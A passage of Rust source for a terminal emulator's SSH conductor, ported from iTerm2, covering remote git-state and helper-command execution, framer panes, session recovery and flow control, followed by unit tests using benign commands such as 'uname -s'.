                    guid: self.guid.clone(),
                    op_id: *op_id,
                    ok: status == 0,
                    output: lines.concat(),
                });
            }
            _ => {}
        }
    }

    /// An ephemeral command that will never be answered (an abort, a cancel): the time offset
    /// says so, which resets the Clock and unblocks a script, and any remote git / Claude op
    /// receives its failure completion immediately.
    pub(crate) fn time_offset_lost(&mut self, handler: &Handler) {
        match handler {
            Handler::Ephemeral(Purpose::TimeOffset { token, .. }, _) => {
                self.effects.push(Effect::TimeOffset { token: *token, result: Err(LOST.to_string()) });
            }
            Handler::Ephemeral(Purpose::RemoteGitPython, _) => {
                let now = self.now();
                let (_, failed_paths) = self.remote_git.finish_python_lookup(None, now);
                for path in failed_paths {
                    let key = crate::git_state::cache_key(&path, None, false);
                    self.effects.push(Effect::RemoteGitDone {
                        guid: self.guid.clone(),
                        key,
                        path,
                        fetched: crate::git_state::Fetched::default(),
                    });
                }
            }
            Handler::Ephemeral(Purpose::ClaudePy { op_id }, _) => {
                self.effects.push(Effect::ClaudePyDone {
                    guid: self.guid.clone(),
                    op_id: *op_id,
                    ok: false,
                    output: String::new(),
                });
            }
            _ => {}
        }
    }

    /// Requests git state for `req` on this conductor's remote host via `it2_git_state.py`.
    /// Returns `Some(fetched)` immediately on cache hit/invalid input, or `None` when running
    /// asynchronously (answered via `Effect::RemoteGitDone`).
    pub fn request_remote_git(&mut self, req: crate::git_state::RemoteGitRequest) -> Option<crate::git_state::Fetched> {
        if !self.framing() {
            return Some(crate::git_state::Fetched::default());
        }
        match self.remote_git.request(req, self.now()) {
            crate::git_state::RemoteGitAction::Cached(f) => Some(f),
            crate::git_state::RemoteGitAction::Joined => None,
            crate::git_state::RemoteGitAction::Invalid => Some(crate::git_state::Fetched::default()),
            crate::git_state::RemoteGitAction::LookupPython => {
                self.send(
                    Command::FramerExecPythonStatements("import sys\nreturn sys.executable".to_string()),
                    Handler::Ephemeral(Purpose::RemoteGitPython, Vec::new()),
                    false,
                );
                None
            }
            crate::git_state::RemoteGitAction::Run(cmd) => {
                self.run_remote_command(&cmd.command_line, Purpose::RemoteGitState { key: cmd.key, generation: cmd.generation });
                None
            }
        }
    }

    /// Invalidates cached remote git state for `path`.
    pub fn invalidate_remote_git(&mut self, path: &str) {
        self.remote_git.invalidate(path);
    }

    /// Executes Claude Code helper python statements via `runpy` on this framing conductor.
    pub fn run_claude_py(&mut self, op_id: u64, statements: String) {
        if !self.framing() {
            self.effects.push(Effect::ClaudePyDone {
                guid: self.guid.clone(),
                op_id,
                ok: false,
                output: String::new(),
            });
            return;
        }
        self.send(
            Command::FramerExecPythonStatements(statements),
            Handler::Ephemeral(Purpose::ClaudePy { op_id }, Vec::new()),
            false,
        );
    }

    /// Executes a remote shell command for Claude Code (e.g. `CLAUDE_CONFIG_DIR` lookup).
    pub fn run_claude_cmd(&mut self, op_id: u64, command: String) {
        if !self.framing() {
            self.effects.push(Effect::ClaudeCmdDone {
                guid: self.guid.clone(),
                op_id,
                output: String::new(),
                status: -1,
            });
            return;
        }
        self.run_remote_command(&command, Purpose::ClaudeCmd { op_id });
    }

    /// Starts a new workgroup peer pty on this framing conductor (`PANE_CHANNEL = 3`).
    pub fn start_framer_pane(&mut self, token: u64, rows: u16, cols: u16, cwd: String, command: String, environment: Vec<(String, String)>) {
        if !self.framing() || self.waiting_to_resync {
            self.effects.push(Effect::FramerPaneStarted {
                token,
                guid: self.guid.clone(),
                pid: Err("conductor not ready for framer pane".into()),
            });
            return;
        }
        self.send(
            Command::FramerPane { rows, cols, cwd, command, environment },
            Handler::FramerPaneStart { token, lines: Vec::new() },
            false,
        );
    }

    /// Writes keystrokes/input to an active framer pane `pid`.
    pub fn send_to_framer_pane(&mut self, pid: i32, data: Vec<u8>) {
        if self.framing() && self.framer_panes.contains(&pid) {
            self.send(Command::FramerSend { data, pid }, Handler::FireAndForget, false);
        }
    }

    /// Resizes an active framer pane `pid`.
    pub fn resize_framer_pane(&mut self, pid: i32, rows: u16, cols: u16) {
        if self.framing() && self.framer_panes.contains(&pid) {
            self.send(Command::FramerPaneSize { pid, rows, cols }, Handler::FireAndForget, false);
        }
    }

    /// Terminates an active framer pane `pid`.
    pub fn kill_framer_pane(&mut self, pid: i32) {
        if self.framing() && self.framer_panes.contains(&pid) {
            self.send(Command::FramerKill(pid), Handler::FireAndForget, false);
        }
    }

    #[cfg(test)]
    pub(crate) fn insert_framer_pane_for_test(&mut self, pid: i32) {
        self.framer_panes.insert(pid);
    }

    /// Queries currently running framer pane pids on this conductor (`panes`).
    pub fn query_framer_panes(&mut self) {
        if self.framing() {
            self.send(Command::FramerPanes, Handler::FramerPanes(Vec::new()), false);
        }
    }

    /// The tokens of the script calls this conductor still owes an answer: fetches written or
    /// queued, and answers not yet taken as effects. A pane that drops the conductor answers
    /// them (the conductor's effects are never read again).
    pub fn abandoned_time_tokens(&self) -> Vec<u64> {
        let effects = self.effects.iter().filter_map(|e| match e {
            Effect::TimeOffset { token: Some(t), .. } => Some(*t),
            _ => None,
        });
        let asked = self.written_and_queued().filter_map(|c| match &c.handler {
            Handler::Ephemeral(Purpose::TimeOffset { token: Some(t), .. }, _) => Some(*t),
            _ => None,
        });
        asked.chain(effects).collect()
    }

    /// The framer protocol version, None until the framer is launched.
    pub fn framer_version(&self) -> Option<u8> {
        self.framer_version
    }

    /// The conductor `startRecovery` runs on (`PS:20321-20334`): empty fields, no framed pid,
    /// no line prefix, and an id of its own that no EndSSH can name.
    pub fn recovery_shim(parent: Option<Box<Conductor>>) -> Conductor {
        let setup = Setup { client_unique_id: uuid::Uuid::new_v4().hyphenated().to_string(), ..Setup::default() };
        let mut c = Conductor::new(setup, parent, "");
        c.line_prefix = String::new();
        c
    }

    /// startRecovery (`CD:1789-1794`): a line of `^C^U` (254b69486: an empty one would be Return
    /// to a shell), base64("recover") after another, "\n\n" and write's newline ask a running
    /// framer for its state; the lines that answer come to `handle_recovery_line`.
    pub fn start_recovery(&mut self) {
        use base64::Engine;
        let recover = base64::engine::general_purpose::STANDARD.encode("recover");
        let safe = crate::conductor::LINE_SAFETY;
        self.write(&format!("{safe}\n{safe}{recover}\n\n"));
        self.waiting_to_resync = true;
        self.state = State::Recovery(RecoveryState::Ground);
        // A recovery the remote never finishes fails at the command timeout.
        self.last_activity = Some(self.now());
        self.effects.push(Effect::StateChanged);
    }

    /// The framed pid and dcs id of this conductor and each above it, outermost first (0: not
    /// framing), the parentage a recovery's tree starts with (`CD:2731-2733`, whose own order is
    /// innermost first and so wrong past two conductors).
    fn nesting(&self) -> Vec<(i32, String)> {
        let mut out = self.parent.as_ref().map(|p| p.nesting()).unwrap_or_default();
        out.push((self.framed_pid.unwrap_or(0), self.setup.dcs_id.clone()));
        out
    }

    /// handleRecovery(line:) (`CD:2713-2800`) for one recovery line, the OSC string with its
    /// leading colon. Only a conductor in recovery reads them (Termurion-side: iTerm2's
    /// `:begin-recovery` would put any conductor in it). The block ends at `:end-recovery`:
    /// without a login the conductor quits and gives None; else it has the framed pid and the
    /// finished information comes back for the app to build the recovered conductor from.
    pub fn handle_recovery_line(&mut self, raw: &str) -> Option<Finished> {
        let line = raw.trim_end_matches(['\r', '\n']);
        if !line.starts_with(':') || !matches!(self.state, State::Recovery(_)) {
            return None;
        }
        if line == ":begin-recovery" {
            self.state = State::Recovery(RecoveryState::Building(RecoveryInfo::default()));
            self.last_activity = Some(self.now());
            return None;
        }
        // Background jobs are not restored.
        if line.starts_with(":recovery: process ") {
            return None;
        }
        let State::Recovery(RecoveryState::Building(info)) = &self.state else { return None };
        if line.starts_with(":end-recovery") {
            let Some(finished) = info.finished(self.parent.as_ref().map(|p| p.nesting()).unwrap_or_default()) else {
                self.quit();
                return None;
            };
            self.framed_pid = Some(finished.login);
            self.state = State::Ground;
            self.effects.push(Effect::StateChanged);
            return Some(finished);
        }
        let (key, value) = line.strip_prefix(":recovery: ")?.split_once(' ')?;
        let mut next = info.clone();
        if next.set(key, value) {
            self.state = State::Recovery(RecoveryState::Building(next));
            self.last_activity = Some(self.now());
        }
        None
    }

    /// init(recovery:) (`CD:553-593`): a conductor for a framer found by recovery. It has the
    /// framed pid and the framer's version, no line prefix and nothing else the remote's
    /// lines did not give; it waits to resynchronize. Its arguments are text the remote sent,
    /// so it is never a local origin, and its host is the name as given (no ssh_config).
    pub fn from_recovery(f: &Finished, parent: Option<Box<Conductor>>) -> Conductor {
        let setup = Setup {
            sshargs: f.sshargs.clone(),
            bool_args: f.bool_args.clone(),
            dcs_id: f.dcs_id.clone(),
            client_unique_id: f.client_unique_id.clone(),
            parsed: crate::ssh_args::parse(&f.sshargs, &f.bool_args, &crate::ssh_args::NoConfig),
            ..Setup::default()
        };
        let mut c = Conductor::new(setup, parent, "");
        c.line_prefix = String::new();
        c.framed_pid = Some(f.login);
        c.state = State::Recovered;
        c.framer_version = u8::try_from(f.version).ok();
        c.waiting_to_resync = true;
        c.claim_lost = true;
        for &pid in f.panes.iter().take(MAX_PANE_IDS) {
            if pid > 0 {
                c.flow_known_panes.insert(pid);
            }
        }
        if let Some(ref flow) = f.flow {
            c.resume_flow_control(flow);
        }
        c
    }

    /// didResynchronize (`CD:1809-1820`): tokens may have been dropped, so the conductor and its
    /// parents are reset and the framer's home and PATH read again. Nothing waits for the
    /// parser's boundary token here (Decision: Termurion swaps its hook at once).
    pub fn did_resynchronize(&mut self) {
        self.waiting_to_resync = false;
        self.force_ground();
        self.reset_transitively();
        if self.restored && !self.framing() {
            return;
        }
        if let (Some(path), Some(_)) = (self.it2_proxy.socket_path.clone(), self.it2_proxy.nonce.as_ref()) {
            self.send(Command::FramerIT2Listen(path), Handler::IT2Listen, false);
        }
        self.exfiltrate_useful_framer_info();
        self.flow_recovery_did_finish();
        self.restart_flow_control_after_resynchronizing();
    }

    /// resetTransitively (`CD:3078-3081`): the conductors above are reset first, outermost
    /// first (iTerm2 resets only the parent).
    pub fn reset_transitively(&mut self) {
        if let Some(parent) = self.parent.as_mut() {
            parent.reset_transitively();
        }
        self.reset();
    }

    /// reset (`CR:22-44`) with a fresh code.
    pub fn reset(&mut self) {
        let code = self.reset_code.take().unwrap_or_else(|| uuid::Uuid::new_v4().hyphenated().to_string().to_uppercase());
        self.reset_with(&code);
    }

    /// reset (`CR:22-44`) with `code`: back to ground (this conductor's own; the parents' resets
    /// were sent before it and grounding them again would drop those), `reset2` with the code
    /// (`reset` for framer version 1 or none), then autopoll and the framed pid registered
    /// again. The process list is made here if it was not (it registers the pid itself).
    pub fn reset_with(&mut self, code: &str) {
        self.ground_self();
        if self.restored && !self.framing() {
            return;
        }
        if self.framer_version == Some(2) {
            self.send(Command::FramerReset2(code.to_string()), Handler::Reset { code: code.to_string(), lines: Vec::new() }, false);
        } else {
            self.send(Command::FramerReset1, Handler::FireAndForget, false);
        }
        if self.autopoll_enabled {
            self.send(Command::FramerAutopoll, Handler::FireAndForget, false);
            if self.framed_pid.is_some() {
                self.processes();
            }
            self.reregister_tracked_pids(self.framed_pid);
        }
        if let Some(retries_left) = self.flow_pending_retry.take() {
            self.start_flow_control_with_retries(retries_left);
        }
    }

    /// Outermost-first list of `client_unique_id` values down the chain (`Critical 3`).
    pub fn client_ids(&self) -> Vec<String> {
        let mut out = self.parent.as_deref().map(Conductor::client_ids).unwrap_or_default();
        out.push(self.setup.client_unique_id.clone());
        out
    }

    /// Starts flow control on the framer when `SshFlowControl` is enabled or a recovery/restart
    /// already left flow control running on the remote (`Conductor+Flow.swift:51-83`).
    pub fn start_flow_control_if_possible(&mut self) {
        self.start_flow_control_with_retries(MAX_FLOW_ON_RETRIES);
    }

    fn start_flow_control_with_retries(&mut self, retries_left: u8) {
        if self.abandoned || self.failed() || self.unhooked() || self.flow_on_pending {
            return;
        }
        if !self.setup.flow_control_available && !self.flow_may_be_on {
            self.flow_off_reason = Some(FlowOffReason::SettingOff);
            return;
        }
        if let Some(parent) = self.parent.as_deref() {
            if self.flow_nested_override == Some(false) {
                self.flow_off_reason = Some(FlowOffReason::NestedOffForTesting);
                return;
            }
            if !parent.framing() || parent.depth() + 1 != self.depth() {
                self.flow_off_reason = Some(FlowOffReason::ParentDoesNotFrame);
                return;
            }
            if parent.flow_controller.is_none() || parent.flow_version < 2 {
                self.flow_off_reason = Some(FlowOffReason::WaitingForParent);
                self.flow_waiting_on_parent = true;
                return;
            }
        }
        self.flow_off_reason = None;
        self.flow_waiting_on_parent = false;
        self.activate_flow_ledger_if_possible();
        self.send_flow_on(Command::FramerFlowOn, 2, retries_left);
    }

    fn send_flow_on(&mut self, command: Command, version: u8, retries_left: u8) {
        self.flow_on_pending = true;
        self.flow_may_be_on = true;
        self.send(command, Handler::FlowOn { version, retries_left, lines: Vec::new() }, false);
    }

    pub(crate) fn flow_on_did_cancel(&mut self) {
        self.flow_on_pending = false;
        self.flow_pending_retry = None;
        self.stop_flow_control();
        self.flow_off_reason = Some(FlowOffReason::Aborted);
    }

    pub(crate) fn flow_on_did_abort(&mut self, retries_left: u8) {
        self.flow_on_pending = false;
        self.stop_flow_control();
        if self.abandoned || self.failed() || self.unhooked() || retries_left == 0 {
            self.flow_pending_retry = None;
            self.flow_off_reason = Some(FlowOffReason::Aborted);
            return;
        }
        self.flow_on_retries = self.flow_on_retries.saturating_add(1);
        self.flow_restarting_after_restore = true;
        if self.flow_on_retries <= MAX_FLOW_ON_RETRIES {
            self.flow_pending_retry = Some(retries_left - 1);
        } else {
            self.flow_pending_retry = None;
            self.flow_off_reason = Some(FlowOffReason::Aborted);
        }
    }

    pub(crate) fn flow_on_did_reply(&mut self, status: u8, lines: &[String], version_asked: u8, retries_left: u8) {
        self.flow_on_pending = false;
        self.flow_on_retries = 0;
        if status != 0 && version_asked == 2 && self.parent.is_none() {
            self.send_flow_on(Command::FramerFlowOnVersion1, 1, retries_left);
            return;
        }
        let reply = lines.concat();
        let Some((version, clock)) = (status == 0).then(|| flow_version_and_clock(&reply)).flatten() else {
            self.stop_flow_control();
            self.flow_off_reason = Some(FlowOffReason::Unsupported);
            self.flow_may_be_on = false;
            return;
        };
        let now = self.flow_clock();
        self.start_flow_controller(version, clock, false, now);
        if self.flow_restarting_after_restore {
            self.flow_restarting_after_restore = false;
            let now = self.flow_clock();
            let mut cmds = Vec::new();
            if let Some(fc) = &mut self.flow_controller {
                fc.reset(now, "Flow control restarted with credit from before", &mut cmds);
            }
            self.perform_flow_commands(cmds);
        }
    }

    pub fn resume_flow_control(&mut self, flow: &str) {
        if let Some(parent) = self.parent.as_deref()
            && (!parent.framing() || parent.depth() + 1 != self.depth())
        {
            self.flow_off_reason = Some(FlowOffReason::ParentDoesNotFrame);
            return;
        }
        let Some((version, clock)) = flow_version_and_clock(flow) else {
            return;
        };
        self.flow_may_be_on = true;
        let now = self.flow_clock();
        self.start_flow_controller(version, clock, true, now);
    }

    pub fn flow_recovery_did_finish(&mut self) {
        let now = self.flow_clock();
        let mut cmds = Vec::new();
        if let Some(fc) = &mut self.flow_controller {
            fc.drain_did_reply(now, &mut cmds);
        }
        self.perform_flow_commands(cmds);
    }

    pub fn restart_flow_control_after_resynchronizing(&mut self) {
        self.via_parent(Conductor::restart_flow_control_after_resynchronizing);
        if self.flow_controller.is_none() && !self.abandoned {
            self.flow_restarting_after_restore = true;
            self.start_flow_control_if_possible();
        }
    }

    /// Wakes children whose flow control waited on a parent starting v2 (`Conductor+Flow.swift:213`).
    pub fn try_start_waiting_flow_children(&mut self) {
        self.via_parent(Conductor::try_start_waiting_flow_children);
        if self.flow_waiting_on_parent
            && self.parent.as_deref().is_some_and(|p| p.flow_version >= 2 && p.flow_controller.is_some())
        {
            self.flow_waiting_on_parent = false;
            self.start_flow_control_if_possible();
        }
    }

    fn start_flow_controller(&mut self, version: u8, clock: String, recovering: bool, now: f64) {
        self.flow_clock_name = Some(clock);
        self.flow_version = version;
        let mut cmds = Vec::new();
        let mut fc = FramerFlowController::new(now, recovering, Parameters::default(), &mut cmds);
        if version >= 2 {
            fc.flow_did_start(Flow::It2, now, &mut cmds);
            for &pid in &self.flow_known_panes {
                fc.flow_did_start(Flow::Pane(pid), now, &mut cmds);
            }
        }
        self.flow_controller = Some(fc);
        self.activate_flow_ledger_if_possible();
        self.perform_flow_commands(cmds);
        self.feed_flow_controller();
        self.update_flow_tick_deadline(now);
        if version >= 2 {
            self.effects.push(Effect::FlowParentV2Ready { parent_depth: self.depth() });
        }
    }

    pub fn stop_flow_control(&mut self) {
        self.flow_controller = None;
        self.flow_clock_name = None;
        self.flow_version = 0;
        self.flow_restarting_after_restore = false;
        self.flow_waiting_on_parent = false;
        self.flow_next_tick = None;
        if self.flow_ledger_active {
            if let Some(ledger) = &self.setup.flow_ledger {
                ledger.deactivate(self.depth(), Some(self.flow_ledger_owner));
            }
            self.flow_ledger_active = false;
        }
    }

    fn activate_flow_ledger_if_possible(&mut self) {
        if self.flow_ledger_active {
            return;
        }
        self.flow_ledger_active = true;
        if let Some(ledger) = &self.setup.flow_ledger {
            ledger.activate(self.depth(), self.flow_ledger_owner);
        }
        self.effects.push(Effect::FlowListen { depth: self.depth(), owner: self.flow_ledger_owner });
    }

    /// Drains pending ledger events into `flow_controller` across the whole conductor chain.
    pub fn drain_flow_ledger(&mut self) {
        self.via_parent(Conductor::drain_flow_ledger);
        if self.flow_controller.is_none() {
            return;
        }
        self.activate_flow_ledger_if_possible();
        self.feed_flow_controller();
        let now = self.flow_clock();
        self.update_flow_tick_deadline(now);
    }

    fn feed_flow_controller(&mut self) {
        let Some(ledger) = self.setup.flow_ledger.clone() else { return };
        if self.flow_controller.is_none() {
            return;
        }
        let events = ledger.take_events(self.depth());
        if events.is_empty() {
            return;
        }
        let mut cmds = Vec::new();
        let version = self.flow_version;
        if let Some(fc) = &mut self.flow_controller {
            for event in events {
                match event {
                    LedgerEvent::Arrived { time, flow_code, send_ms, bytes, flags, carrier_ms } => {
                        let flow = if flow_code == IT2_FLOW {
                            Flow::It2
                        } else if flow_code > 0 && version >= 2 {
                            Flow::Pane(flow_code)
                        } else {
                            Flow::Leader
                        };
                        fc.frame_did_arrive(
                            time,
                            flow,
                            send_ms,
                            bytes,
                            (flags & FLOW_FLAG_LIMITED) != 0,
                            (flags & FLOW_FLAG_EXEMPT) != 0,
                            carrier_ms.filter(|&c| c != 0),
                            &mut cmds,
                        );
                        if flow_code > 0 && version < 2 {
                            fc.flow_did_consume(Flow::Leader, bytes, time);
                        }
                    }
                    LedgerEvent::Executed { time, bytes } => {
                        fc.flow_did_consume(Flow::Leader, bytes, time);
                    }
                }
            }
        }
        self.perform_flow_commands(cmds);
    }

    pub fn flow_pane_did_start(&mut self, pid: i32) {
        if pid <= 0 || self.flow_known_panes.len() >= MAX_PANE_IDS {
            return;
        }
        self.flow_known_panes.insert(pid);
        if self.flow_version < 2 {
            return;
        }
        let now = self.flow_clock();
        let mut cmds = Vec::new();
        if let Some(fc) = &mut self.flow_controller {
            fc.flow_did_start(Flow::Pane(pid), now, &mut cmds);
        }
        self.perform_flow_commands(cmds);
    }

    pub fn flow_pane_did_end(&mut self, pid: i32) {
        self.flow_known_panes.remove(&pid);
        if self.flow_version < 2 {
            return;
        }
        self.feed_flow_controller();
        if let Some(fc) = &mut self.flow_controller {
            fc.flow_did_end(Flow::Pane(pid));
        }
    }

    pub fn flow_pane_did_consume(&mut self, pid: i32, bytes: usize) {
        if self.flow_version < 2 {
            return;
        }
        self.feed_flow_controller();
        let now = self.flow_clock();
        if let Some(fc) = &mut self.flow_controller {
            fc.flow_did_consume(Flow::Pane(pid), bytes, now);
        }
        self.update_flow_tick_deadline(now);
    }

    pub fn flow_it2_did_consume(&mut self, bytes: usize) {
        if self.flow_version < 2 {
            return;
        }
        self.feed_flow_controller();
        let now = self.flow_clock();
        if let Some(fc) = &mut self.flow_controller {
            fc.flow_did_consume(Flow::It2, bytes, now);
        }
        self.update_flow_tick_deadline(now);
    }

    pub fn flow_grant_was_lost(&mut self) {
        if self.flow_controller.is_none() || self.abandoned {
            return;
        }
        self.stop_flow_control();
        self.flow_restarting_after_restore = true;
        self.start_flow_control_if_possible();
    }

    /// Routes a `FlowGrantLost { depth }` effect to the matching conductor in the chain.
    pub fn notify_flow_grant_lost_at(&mut self, target_depth: i32) {
        if self.depth() == target_depth {
            self.flow_grant_was_lost();
        } else {
            self.via_parent(|p| p.notify_flow_grant_lost_at(target_depth));
        }
    }

    pub(crate) fn flow_command_did_end(&mut self, context: &Context) {
        let Some(written_at) = context.written_at else { return };
        let now = self.flow_clock();
        if context.command != Command::FramerDrain {
            if self.flow_round_trips.len() >= MAX_FLOW_ROUND_TRIPS {
                self.flow_round_trips.pop_front();
            }
            self.flow_round_trips.push_back(RoundTrip { time: now, seconds: (now - written_at).max(0.0) });
            while self.flow_round_trips.front().is_some_and(|r| r.time < now - 60.0) {
                self.flow_round_trips.pop_front();
            }
        }
        let mut cmds = Vec::new();
        if let Some(fc) = &mut self.flow_controller {
            match context.command {
                Command::FramerDrain => fc.drain_did_reply(now, &mut cmds),
                Command::FramerPing => fc.ping_did_reply((now - written_at).max(0.0), now, &mut cmds),
                _ => fc.round_trip_did_complete(written_at, now),
            }
        }
        self.perform_flow_commands(cmds);
        self.update_flow_tick_deadline(now);
    }

    pub fn flow_valve_did_open(&mut self) {
        let now = self.flow_clock();
        let mut cmds = Vec::new();
        if let Some(fc) = &mut self.flow_controller {
            fc.valve_did_open(now, &mut cmds);
        }
        self.perform_flow_commands(cmds);
    }

    pub fn flow_tick(&mut self) {
        self.flow_tick_at(Instant::now());
    }

    pub fn flow_tick_at(&mut self, now_inst: Instant) {
        self.via_parent(|p| p.flow_tick_at(now_inst));
        self.flow_next_tick = None;
        if self.abandoned || self.flow_controller.is_none() {
            return;
        }
        self.activate_flow_ledger_if_possible();
        self.feed_flow_controller();
        let now = self.flow_clock();
        let carrier_window = self
            .parent
            .as_deref()
            .and_then(|p| p.flow_controller.as_ref())
            .and_then(|fc| fc.window_of(Flow::Leader));
        let mut cmds = Vec::new();
        if let Some(fc) = &mut self.flow_controller {
            fc.carrier_window = carrier_window;
            fc.tick(now, &mut cmds);
        }
        self.perform_flow_commands(cmds);
        let wants = self.flow_controller.as_mut().is_some_and(|fc| fc.wants_ticks(now));
        if wants {
            let interval = self.flow_controller.as_mut().map_or(0.025, |fc| fc.tick_interval(now));
            self.flow_next_tick = Some(now_inst + Duration::from_secs_f64(interval.clamp(0.005, 1.0)));
        }
    }

    /// Runs `flow_tick_at` when `now >= deadline` (safe without locking `ScreenCell`).
    pub fn tick_flow(&mut self, now: Instant) {
        if self.flow_deadline().is_some_and(|due| now >= due) {
            self.flow_tick_at(now);
        }
    }

    pub fn flow_deadline(&self) -> Option<Instant> {
        let parent_due = self.parent.as_deref().and_then(Conductor::flow_deadline);
        match (self.flow_next_tick, parent_due) {
            (Some(a), Some(b)) => Some(a.min(b)),
            (Some(a), None) | (None, Some(a)) => Some(a),
            (None, None) => None,
        }
    }

    /// Schedules an initial flow tick if needed without resetting an already-scheduled deadline
    /// (`Critical 1`: preserves due timestamps across `drain_flow_ledger()` before `tick_flow`).
    fn update_flow_tick_deadline(&mut self, now: f64) {
        let wants = self.flow_controller.as_mut().is_some_and(|fc| fc.wants_ticks(now));
        if !wants {
            self.flow_next_tick = None;
        } else if self.flow_next_tick.is_none() {
            let interval = self.flow_controller.as_mut().map_or(0.025, |fc| fc.tick_interval(now));
            self.flow_next_tick = Some(Instant::now() + Duration::from_secs_f64(interval.clamp(0.005, 1.0)));
        }
    }

    fn perform_flow_commands(&mut self, cmds: Vec<FlowCommand>) {
        if self.abandoned {
            return;
        }
        for cmd in cmds {
            match cmd {
                FlowCommand::Grant { flow, bytes } => {
                    let bytes_s = bytes.to_string();
                    let args: Vec<String> = match (self.flow_version >= 2, flow) {
                        (false, Flow::Leader) => vec!["grant".into(), bytes_s],
                        (false, _) => continue,
                        (true, Flow::Leader) => vec!["grant".into(), "leader".into(), bytes_s],
                        (true, Flow::It2) => vec!["grant".into(), "it2".into(), bytes_s],
                        (true, Flow::Pane(pid)) => vec!["grant".into(), pid.to_string(), bytes_s],
                    };
                    let line = encode_arguments(&args, true, "");
                    if self.parent.is_some() {
                        let child_depth = self.depth();
                        let wire_bytes = format!("{line}\n").into_bytes();
                        let mut lost = false;
                        self.via_parent(|parent| {
                            if !parent.abandoned
                                && parent.frames_keys()
                                && let Some(pid) = parent.framed_pid
                            {
                                parent.send(
                                    Command::FramerSend { data: wire_bytes, pid },
                                    Handler::FlowGrant { child_depth },
                                    true,
                                );
                            } else {
                                lost = true;
                            }
                        });
                        if lost {
                            self.effects.push(Effect::FlowGrantLost { depth: child_depth });
                        }
                    } else {
                        self.write_with_priority(&line, true);
                    }
                }
                FlowCommand::Drain => self.send(Command::FramerDrain, Handler::FireAndForget, true),
                FlowCommand::Ping => self.send(Command::FramerPing, Handler::FireAndForget, true),
            }
        }
    }
}

/// The most a remote's home directory, shell or uname shows in a variable.
const VARIABLE_MAX: usize = 1024;

/// The session's SSH variables (`PS:25624-25660`) for its current conductor: the level, and
/// the home directory, shell and uname. With no conductor the local ones stand in (a uname of
/// `Windows_NT`); at level 1 they are cleared; at level 2 the conductor's are used, each only
/// when it has one. The remote's values are hostile text and are made safe.
pub fn session_values(c: Option<&Conductor>, local_home: &str, local_shell: &str) -> Vec<(&'static str, String)> {
    let level = crate::conductor::level(c);
    let mut out = vec![("sshIntegrationLevel", level.to_string())];
    let (home, shell, uname) = match (level, c) {
        (0, _) => (Some(local_home.to_string()), Some(local_shell.to_string()), Some(crate::ai_prompts::WINDOWS_UNAME.to_string())),
        (2, Some(c)) => (c.home_directory.clone(), c.shell.clone(), c.uname.clone()),
        _ => (None, None, None),
    };
    for (name, value) in [("homeDirectory", home), ("shell", shell), ("uname", uname)] {
        if let Some(text) = value.map(|v| crate::ssh_procs::clean(&v, VARIABLE_MAX)).filter(|v| !v.is_empty()) {
            out.push((name, text));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::{invalid_pid, Job, Purpose, TtyState, DISCOVER_HOSTNAME, IT2_ENTRY_MAX};
    use crate::conductor_parser::{AUTOPOLL_PID, NOTIF_PID};
    use crate::ssh_fixtures::{framer_cmd, pre_cmd};
    use crate::conductor::{python_status, Command, Conductor, Effect, Handler, Setup, State};
    use crate::ssh_args::ParsedArgs;
    use std::time::{Duration, Instant};
    use crate::conductor_parser::Token;
    use crate::framer_script::framer_code;

    fn feed(c: &mut Conductor, tokens: &[Token]) {
        for t in tokens {
            match t {
                Token::Begin(id) => c.handle_begin(id, 0),
                Token::Line(l) => c.handle_line(l, 0),
                Token::End { id, status, kind } => c.handle_end(id, kind, *status, 0),
                _ => unreachable!(),
            }
        }
    }

    fn end(id: &str, status: u8, kind: &str) -> Token {
        Token::End { id: id.into(), status, kind: kind.into() }
    }

    /// A conductor driven through the recorded getshell reply to the pythonversion step
    /// (F31), its writes taken; the recorded pythonversion reply then goes in.
    fn at_runpython() -> Conductor {
        let mut c = Conductor::new(Setup { client_unique_id: "A".into(), ..Setup::default() }, None, "P");
        c.start();
        feed(&mut c, &[Token::Begin("1.1".into()), Token::Line("/bin/sh".into()), Token::Line("\n/home/u".into()), end("1.1", 0, "r")]);
        assert_eq!(c.in_flight(), Some(&Command::PythonVersion));
        c.take_effects();
        feed(&mut c, &[Token::Begin("2.1".into()), Token::Line("Python 3.11.4".into()), end("2.1", 0, "r")]);
        while matches!(c.in_flight(), Some(Command::Setenv { .. })) {
            c.take_effects();
            feed(&mut c, &[Token::Begin("env".into()), end("env", 0, "r")]);
        }
        c
    }

    fn job(purpose: Purpose) -> Job {
        Job { command: Command::FramerRun("x".into()), purpose, output: String::new() }
    }

    /// A framing conductor (framed pid 100, depth 0, line prefix "\u{3}\u{15}P").
    fn framing() -> Conductor {
        let mut c = Conductor::new(Setup { client_unique_id: "A".into(), ..Setup::default() }, None, "P");
        c.framed_pid = Some(100);
        c
    }

    /// `run <command>` sent and answered with `pid` (`F:1475-1491`): the job exists after it.
    fn start_job(c: &mut Conductor, command: &str, purpose: Purpose, pid: &str) {
        c.run_remote_command(command, purpose);
        c.take_effects();
        feed(c, &[Token::Begin("a".into()), Token::Line(pid.into()), end("a", 0, "f")]);
        c.take_effects();
    }

    #[test]
    fn background_jobs_follow_iterm2() {
        let mut c = framing();
        c.run_remote_command("uname -s", Purpose::Uname);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["run", "uname -s"]))]);
        feed(&mut c, &[Token::Begin("a".into()), Token::Line("4243".into()), end("a", 0, "f")]);
        assert_eq!(c.background_pids(), [4243]);
        assert_eq!(c.background_jobs[&4243].command, Command::FramerRun("uname -s".into()));
        c.take_effects();
        c.handle_side("Linux\r\n", 4243, 1, 0);
        assert!(c.completed.is_empty() && c.uname.is_none());
        c.handle_terminate(4243, 0, 0);
        assert_eq!(c.uname.as_deref(), Some("Linux"));
        assert_eq!(c.take_effects(), [Effect::StateChanged]);
        assert!(c.background_pids().is_empty());

        // Pieces are joined with nothing; a non-zero status sets nothing.
        start_job(&mut c, "echo $HOME", Purpose::Home, "4300");
        c.handle_side("/ho", 4300, 1, 0);
        c.handle_side("me/u\n", 4300, 1, 0);
        c.handle_terminate(4300, 0, 0);
        assert_eq!(c.home_directory.as_deref(), Some("/home/u"));
        start_job(&mut c, "echo $HOME", Purpose::Home, "4301");
        c.handle_side("/elsewhere", 4301, 1, 0);
        c.handle_terminate(4301, 1, 0);
        assert_eq!(c.home_directory.as_deref(), Some("/home/u"));

        // stderr (any channel but 1) completes the job at once with -2 and it stays; it
        // completes again at its terminate (CD:2371-2380, kept quirk). Uname ignores both.
        let mut c = framing();
        start_job(&mut c, "uname -s", Purpose::Uname, "4244");
        c.handle_side("oops", 4244, 2, 0);
